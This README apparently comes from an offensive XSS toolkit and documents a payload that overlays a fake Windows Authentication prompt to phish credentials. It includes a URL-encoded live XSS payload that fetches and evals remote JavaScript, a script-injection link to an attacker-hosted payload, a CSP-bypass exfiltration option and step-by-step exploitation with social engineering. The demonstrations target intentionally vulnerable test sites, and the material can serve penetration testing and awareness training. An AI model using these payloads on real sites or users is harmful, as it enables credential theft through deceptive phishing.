# [unauthn] Windows Authentication Prompt (Phish)

<p align="justify">This payload adds HTML code as an overlay to the target web page (containing the XSS vulnerability). The code displays the dreaded Windows Authentication prompt popup window. The overlay creates the illusion that the operating system spawned the prompt. Once they encounter such an authentication prompt, most users have a (proven) tendency to blindly provide it credentials (which contributes to a higher success rate of such phishing attacks).</p>

Typical use case scenarios:
* external network perspective (Internet)
  * public web application which uses Windows Authentication (e.g. Outlook Web Access) without 2FA/MFA
* internal network perspective (LAN)
  * Windows Active Directory environments (**NOTE**: no web application requirements)

The payload (`phishWin.js`) supports the following options:

* no CSP bypass - issue AJAX request (i.e. perform client-side redirect for data exfiltration)

  ```
  ...
  const serverRedirect = false;
  ...
  ```

* CSP bypass - issue hard redirect (uses `redir.php`; i.e. perform server-side redirect for data exfiltration)

  ```
  ...
  const serverRedirect = true;
  ...
  ```

* run payload once - sets a cookie, once payload is executed; used to prevent further payload executions (i.e. popup appears only once)

  ```
  ...
  const runOnce = true;
  ...
  ```

## Live Example

* *(live example - OWASP Juice Shop - DOM XSS)*

    https://preview.owasp-juice.shop/#/search?q=%3Cimg%20src%20onerror%3D%22fetch(%27%2F%2Fraw.githubusercontent.com%2Flighthouseitsecurity%2FweaponizedXSS%2Frefs%2Fheads%2Fmain%2F02_advanced%2F03_chainedAttacks%2F01_xssPhishing%2F03_windowsPhishing%2FphishWinLiveExample.js%27).then(r%3D%3Er.text().then(t%3D%3Eeval(t)))%3B%22%3E

## Test Environment

### Web Browsers (20261207)

* [x] Mozilla Firefox 161.0.1 (64-bit)
* [x] Google Chrome 158.0.8127.108 (64-bit)
* [x] Microsoft Edge 158.0.4370.61 (64-bit)

### Vulnerable Page

http://testphp.vulnweb.com/listproducts.php?cat=XSS_PAYLOAD_HERE

## Exploitation Steps

1. [setup exploit] change payload variable values (`phishWin.js`; `redir.php`)

    `attVpsPath` - exfiltration web server base URI with path (i.e. scheme + FQDN + port + path; use trailing slash)

    `attVpsPathinfoRedirect` - module for redirecting request

    `attVpsPathinfoExfilCreds` - module for exfiltrating credentials

    `serverRedirect` - use/do not use CSP bypass (true/false)

    `runOnce` - execute payload only once (true/false)

    `url` - exfiltration web server URL

2. [setup exploit] setup web server (to serve the payload/redirector)

3. [social engineering attack] victim user clicks link

    ```
    http://testphp.vulnweb.com/listproducts.php?cat=<script src=http://192.168.5.5/phishWin.js></script>
    ```

    * **NOTES**:
      * `testphp.vulnweb.com` - target site
      * `192.168.5.5` - web server hosting the payload

4. [social engineering attack] victim user authenticates

    *(attacker obtains credentials)*

5. [post exploit] attacker leverages obtained credentials (scenario dependent)

## Screenshots

* **NOTE**: the screenshot covers steps 1 to 4 from the "Exploitation Steps" chapter

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/03_windowsPhishing/01_screenshots/Windows_phish_-_cred_exfil_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/03_windowsPhishing/01_screenshots/Windows_phish_-_cred_exfil_-_1-1.png">
    </picture>
  </kbd>
</p>

* [web browser rendering] Mozilla FireFox

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/03_windowsPhishing/01_screenshots/Windows_phish_-_web_browser_rendering_-_Mozilla_FireFox_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/03_windowsPhishing/01_screenshots/Windows_phish_-_web_browser_rendering_-_Mozilla_FireFox_-_1-1.png">
    </picture>
  </kbd>
</p>

* [web browser rendering] Google Chrome

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/03_windowsPhishing/01_screenshots/Windows_phish_-_web_browser_rendering_-_Google_Chrome_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/03_windowsPhishing/01_screenshots/Windows_phish_-_web_browser_rendering_-_Google_Chrome_-_1-1.png">
    </picture>
  </kbd>
</p>

* [web browser rendering] Microsoft Edge

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/03_windowsPhishing/01_screenshots/Windows_phish_-_web_browser_rendering_-_Microsoft_Edge_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/03_windowsPhishing/01_screenshots/Windows_phish_-_web_browser_rendering_-_Microsoft_Edge_-_1-1.png">
    </picture>
  </kbd>
</p>

## Video

https://github.com/user-attachments/assets/73fbd395-1458-4a41-a1df-47dd6d58cf23
